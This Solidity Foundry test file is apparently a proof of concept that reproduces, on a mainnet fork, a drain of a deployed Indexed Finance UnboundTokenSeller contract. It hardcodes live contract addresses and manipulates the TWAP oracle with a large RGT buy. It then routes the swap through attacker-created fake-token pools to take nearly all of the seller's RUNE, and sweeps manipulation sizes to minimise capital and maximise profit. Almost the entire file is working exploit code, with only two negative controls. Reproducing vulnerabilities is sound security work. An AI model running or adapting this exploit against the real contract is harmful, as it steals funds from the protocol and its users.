// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/Interfaces.sol";
import "../src/FakeToken.sol";

/// @title EX-36 Indexed Finance UnboundTokenSeller — live-state fork re-derivation
/// @notice Pinned at Ethereum block 26682333 (2026-12-22 00:24:59 UTC).
///         Re-derives the TWAP-manipulation + arbitrary-path premium drain from deployed bytecode,
///         measures optimized minimum capital and profit, and runs independent negative controls.
contract IndexedSellerForkTest is Test {
    address constant RUNE = 0x3155BA85D5F96b2d030a4966AF206230e46849cb;
    address constant RGT  = 0xD291E7a03283640FDc51b121aC401383A46cC623;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address constant ROUTER  = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant ORACLE  = 0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A;
    address constant SELLER  = 0xBe54f877a0B4B85c01456af1ec95426C70925334;
    address constant DEGEN   = 0x126c121f99e1E211dF2e5f8De2d96Fa36647c855;

    struct Result {
        bool ok;
        uint256 wethStart;
        uint256 wethEnd;
        uint256 profitWeth;
        uint256 dRgt;
        uint256 premiumRune;
        uint256 sellerRuneBefore;
        uint256 sellerRuneAfter;
        uint256 rgtBought;
        uint256 gasUsed;
        bytes err;
    }

    function setUp() public {
        // RPC fork block is supplied on the CLI: --fork-block-number 26682333
    }

    function _pairReserves(address tokenA, address tokenB) internal view returns (address pair, uint112 rA, uint112 rB) {
        pair = IUniswapV2Factory(FACTORY).getPair(tokenA, tokenB);
        require(pair != address(0), "no pair");
        (uint112 r0, uint112 r1,) = IUniswapV2Pair(pair).getReserves();
        if (IUniswapV2Pair(pair).token0() == tokenA) {
            (rA, rB) = (r0, r1);
        } else {
            (rA, rB) = (r1, r0);
        }
    }

    /// @dev Runs one complete exploit scenario against a fresh snapshot.
    ///      seedRatioX1000 = RGT seed on FAKE/RGT pair as (seedRatioX1000/1000) * D (e.g. 2000 => 2*D).
    function _runScenario(
        uint256 manipWeth,
        uint256 runeSeedWeth,
        uint256 seedRatioX1000,
        bool waitTwap
    ) internal returns (Result memory res) {
        // fresh snapshots are handled by callers; here we mutate current state
        vm.deal(address(this), 100 ether);
        uint256 totalWeth = manipWeth + runeSeedWeth;
        IWETH(WETH).deposit{value: totalWeth}();
        uint256 wethStart = IERC20(WETH).balanceOf(address(this));
        IERC20(WETH).approve(ROUTER, type(uint256).max);

        uint256 t0 = ((block.timestamp / 3600) + 1) * 3600;
        vm.warp(t0);

        // tiny RUNE purchase to seed the attacker-controlled path pool
        {
            address[] memory p = new address[](2);
            p[0] = WETH; p[1] = RUNE;
            if (runeSeedWeth > 0) {
                IUniswapV2Router02(ROUTER).swapExactTokensForTokens(runeSeedWeth, 0, p, address(this), block.timestamp);
            }
        }

        // manipulation buy of RGT
        uint256 rgtBefore = IERC20(RGT).balanceOf(address(this));
        {
            address[] memory p = new address[](2);
            p[0] = WETH; p[1] = RGT;
            IUniswapV2Router02(ROUTER).swapExactTokensForTokens(manipWeth, 0, p, address(this), block.timestamp);
        }
        uint256 rgtBought = IERC20(RGT).balanceOf(address(this)) - rgtBefore;
        res.rgtBought = rgtBought;

        bool okRune = IIndexedOracle(ORACLE).updatePrice(RUNE);
        bool okRgt  = IIndexedOracle(ORACLE).updatePrice(RGT);
        assertTrue(okRune, "oracle update RUNE failed");
        assertTrue(okRgt, "oracle update RGT failed");

        if (waitTwap) {
            vm.warp(t0 + 1300);
            vm.roll(block.number + 120);
        } else {
            vm.warp(t0 + 60);
        }

        uint256 sellerRuneBal = IERC20(RUNE).balanceOf(SELLER);
        res.sellerRuneBefore = sellerRuneBal;
        uint256 targetMax = sellerRuneBal - 1;

        // binary search D such that calcOutGivenIn(RGT, RUNE, D) <= seller balance - 1
        uint256 lo = 0;
        uint256 hi = 1e24;
        for (uint256 i = 0; i < 60; i++) {
            uint256 mid = (lo + hi + 1) / 2;
            try IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, mid) returns (uint256 m) {
                if (m <= targetMax) lo = mid; else hi = mid - 1;
            } catch {
                hi = mid - 1;
            }
        }
        uint256 amountOutRgt = lo;
        res.dRgt = amountOutRgt;
        if (amountOutRgt == 0) {
            res.ok = false;
            res.err = bytes("D=0");
            return res;
        }

        uint256 rgtSeed = amountOutRgt * seedRatioX1000 / 1000;
        if (rgtSeed <= amountOutRgt) rgtSeed = amountOutRgt + 1;
        if (rgtBought < rgtSeed) {
            res.ok = false;
            res.err = bytes("insufficient RGT for seed");
            res.wethEnd = IERC20(WETH).balanceOf(address(this));
            return res;
        }

        uint256 gasStart = gasleft();

        FakeToken fake = new FakeToken();
        fake.mint(address(this), 1e40);
        IUniswapV2Factory(FACTORY).createPair(RUNE, address(fake));
        IUniswapV2Factory(FACTORY).createPair(address(fake), RGT);

        IERC20(RUNE).approve(ROUTER, type(uint256).max);
        IERC20(RGT).approve(ROUTER, type(uint256).max);
        fake.approve(ROUTER, type(uint256).max);

        uint256 runeSeed = 1e9; // wei RUNE
        uint256 fakeSeed1 = 1e30;
        uint256 fakeSeed2 = 1e24;
        IUniswapV2Router02(ROUTER).addLiquidity(
            RUNE, address(fake), runeSeed, fakeSeed1, 0, 0, address(this), block.timestamp
        );
        IUniswapV2Router02(ROUTER).addLiquidity(
            address(fake), RGT, fakeSeed2, rgtSeed, 0, 0, address(this), block.timestamp
        );

        address[] memory path = new address[](3);
        path[0] = RUNE;
        path[1] = address(fake);
        path[2] = RGT;

        try IUnboundTokenSeller(SELLER).executeSwapTokensForExactTokens(
            RUNE, RGT, amountOutRgt, path
        ) returns (uint256 premium) {
            res.premiumRune = premium;
            res.ok = true;
        } catch (bytes memory reason) {
            res.ok = false;
            res.err = reason;
            res.gasUsed = gasStart - gasleft();
            res.wethEnd = IERC20(WETH).balanceOf(address(this));
            return res;
        }
        res.sellerRuneAfter = IERC20(RUNE).balanceOf(SELLER);

        // unwind attacker-controlled liquidity
        {
            address p1 = IUniswapV2Factory(FACTORY).getPair(RUNE, address(fake));
            uint256 lp1 = IERC20(p1).balanceOf(address(this));
            IERC20(p1).approve(ROUTER, type(uint256).max);
            IUniswapV2Router02(ROUTER).removeLiquidity(RUNE, address(fake), lp1, 0, 0, address(this), block.timestamp);
            address p2 = IUniswapV2Factory(FACTORY).getPair(address(fake), RGT);
            uint256 lp2 = IERC20(p2).balanceOf(address(this));
            IERC20(p2).approve(ROUTER, type(uint256).max);
            IUniswapV2Router02(ROUTER).removeLiquidity(address(fake), RGT, lp2, 0, 0, address(this), block.timestamp);
        }

        // restore RGT price / realise RUNE into WETH
        {
            uint256 rgtBal = IERC20(RGT).balanceOf(address(this));
            address[] memory p = new address[](2);
            p[0] = RGT; p[1] = WETH;
            if (rgtBal > 0) IUniswapV2Router02(ROUTER).swapExactTokensForTokens(rgtBal, 0, p, address(this), block.timestamp);
        }
        {
            uint256 runeBal = IERC20(RUNE).balanceOf(address(this));
            address[] memory p = new address[](2);
            p[0] = RUNE; p[1] = WETH;
            if (runeBal > 0) IUniswapV2Router02(ROUTER).swapExactTokensForTokens(runeBal, 0, p, address(this), block.timestamp);
        }

        res.gasUsed = gasStart - gasleft();
        res.wethStart = wethStart;
        res.wethEnd = IERC20(WETH).balanceOf(address(this));
        if (res.wethEnd > res.wethStart) res.profitWeth = res.wethEnd - res.wethStart;
        else res.profitWeth = 0;
    }

    function _logResult(string memory tag, Result memory r) internal {
        emit log_string(tag);
        emit log_named_uint("  ok (uint)", r.ok ? 1 : 0);
        emit log_named_uint("  WETH start (wei)", r.wethStart);
        emit log_named_uint("  WETH end (wei)", r.wethEnd);
        emit log_named_uint("  net profit WETH (wei)", r.wethEnd >= r.wethStart ? r.wethEnd - r.wethStart : 0);
        if (r.wethEnd < r.wethStart) emit log_named_uint("  net loss WETH (wei)", r.wethStart - r.wethEnd);
        emit log_named_uint("  RGT bought (wei)", r.rgtBought);
        emit log_named_uint("  D RGT delivered (wei)", r.dRgt);
        emit log_named_uint("  premium RUNE paid (wei)", r.premiumRune);
        emit log_named_uint("  seller RUNE before (wei)", r.sellerRuneBefore);
        emit log_named_uint("  seller RUNE after (wei)", r.sellerRuneAfter);
        emit log_named_uint("  attack path gas", r.gasUsed);
    }

    /// 1) Reproduce at dossier-like size on live state (0.506739868 WETH manipulation)
    function test_liveState_originalSize() public {
        Result memory r = _runScenario(0.506739868 ether, 0.0005 ether, 2000, true);
        _logResult("liveState original-size W=0.506739868 WETH", r);
        assertTrue(r.ok, "exploit must succeed");
        assertGt(r.premiumRune, 11_000 ether, "must drain nearly all seller RUNE");
        assertGt(r.wethEnd, r.wethStart, "must be net profitable in WETH");
    }

    /// 2) Optimized minimum-capital scenario (seed ratio 2.0x D)
    function test_liveState_optimizedSize() public {
        Result memory r = _runScenario(0.09 ether, 0.000001 ether, 2000, true);
        _logResult("liveState optimized W=0.09 WETH", r);
        assertTrue(r.ok, "optimized exploit must succeed");
        assertGt(r.premiumRune, 11_000 ether, "must drain nearly all seller RUNE");
        assertGt(r.wethEnd, r.wethStart, "must be net profitable in WETH");
    }

    /// 3) Binary search minimum manipulation size that still drains the full seller balance
    function test_liveState_minCapitalSearch() public {
        uint256 snap = vm.snapshotState();
        // Scan downward over candidate manipulation sizes with a tight 1.05x RGT seed.
        uint256[7] memory candidates = [
            uint256(0.070 ether),
            0.065 ether,
            0.060 ether,
            0.057 ether,
            0.055 ether,
            0.053 ether,
            0.050 ether
        ];
        uint256 floorWeth = 0;
        for (uint256 i = 0; i < candidates.length; i++) {
            Result memory r = _runScenario(candidates[i], 0.000001 ether, 1050, true);
            emit log_named_uint("candidate manip WETH (wei)", candidates[i]);
            emit log_named_uint("  success (1=yes)", r.ok ? 1 : 0);
            emit log_named_uint("  profit WETH (wei)", r.wethEnd >= r.wethStart ? r.wethEnd - r.wethStart : 0);
            emit log_named_uint("  D RGT (wei)", r.dRgt);
            emit log_named_uint("  RGT bought (wei)", r.rgtBought);
            emit log_named_uint("  premium RUNE (wei)", r.premiumRune);
            if (r.ok && r.premiumRune > 11_000 ether) {
                floorWeth = candidates[i];
            }
            vm.revertToState(snap);
            snap = vm.snapshotState();
        }
        emit log_named_uint("lowest successful candidate WETH (wei)", floorWeth);
        assertGt(floorWeth, 0, "at least one candidate must succeed");
    }

    /// 3b) Profit-maximizing manipulation size sweep (seed ratio 2.0x D)
    function test_liveState_profitSweep() public {
        uint256 snap = vm.snapshotState();
        uint256[7] memory sizes = [
            uint256(0.10 ether),
            0.20 ether,
            0.30 ether,
            0.50 ether,
            0.75 ether,
            1.00 ether,
            1.50 ether
        ];
        for (uint256 i = 0; i < sizes.length; i++) {
            Result memory r = _runScenario(sizes[i], 0.000001 ether, 2000, true);
            emit log_named_uint("profit sweep manip WETH (wei)", sizes[i]);
            emit log_named_uint("  success (1=yes)", r.ok ? 1 : 0);
            emit log_named_uint("  net profit WETH (wei)", r.wethEnd >= r.wethStart ? r.wethEnd - r.wethStart : 0);
            emit log_named_uint("  D RGT (wei)", r.dRgt);
            emit log_named_uint("  premium RUNE (wei)", r.premiumRune);
            vm.revertToState(snap);
            snap = vm.snapshotState();
        }
    }

    /// 4) Negative control: no 20-minute TWAP wait -> oracle has no usable observation and call reverts
    function test_negativeControl_noTwapWait_reverts() public {
        uint256 snap = vm.snapshotState();
        Result memory r = _runScenario(0.506739868 ether, 0.000001 ether, 2000, false);
        emit log_named_uint("no-wait success (1=yes)", r.ok ? 1 : 0);
        emit log_named_uint("no-wait premium RUNE (wei)", r.premiumRune);
        emit log_named_uint("no-wait seller RUNE after (wei)", IERC20(RUNE).balanceOf(SELLER));
        assertFalse(r.ok, "exploit must revert before TWAP minimum elapsed");
        assertEq(IERC20(RUNE).balanceOf(SELLER), 11209545628035386346553, "seller balance unchanged");
        vm.revertToState(snap);
    }

    /// 5) Negative control: fair TWAP (no manipulation) cannot drain seller balance
    function test_negativeControl_fairPrice_noDrain() public {
        uint256 snap = vm.snapshotState();
        // Do not buy RGT; just record oracle observation at T0
        vm.deal(address(this), 1 ether);
        IWETH(WETH).deposit{value: 0.001 ether}();
        IERC20(WETH).approve(ROUTER, type(uint256).max);
        uint256 t0 = ((block.timestamp / 3600) + 1) * 3600;
        vm.warp(t0);
        IIndexedOracle(ORACLE).updatePrice(RUNE);
        IIndexedOracle(ORACLE).updatePrice(RGT);
        vm.warp(t0 + 1300);
        vm.roll(block.number + 120);

        // calcOutGivenIn for 100 RGT at fair price must be far below the 11,209 RUNE stash
        uint256 outFor100 = IUnboundTokenSeller(SELLER).calcOutGivenIn(RGT, RUNE, 100 ether);
        emit log_named_uint("fair-TWAP RUNE out for 100 RGT (wei)", outFor100);
        emit log_named_uint("seller RUNE balance (wei)", IERC20(RUNE).balanceOf(SELLER));
        assertLt(outFor100, 1_000 ether, "fair price cannot drain anything close to stash");

        // And computeTwoWayAveragePrice for RGT/RUNE at fair price gives sane values
        (uint224 rgtAvg, ) = IIndexedOracle(ORACLE).computeTwoWayAveragePrice(RGT, 1200, 172800);
        emit log_named_uint("fair-TWAP RGT priceAverage", rgtAvg);
        vm.revertToState(snap);
    }
}
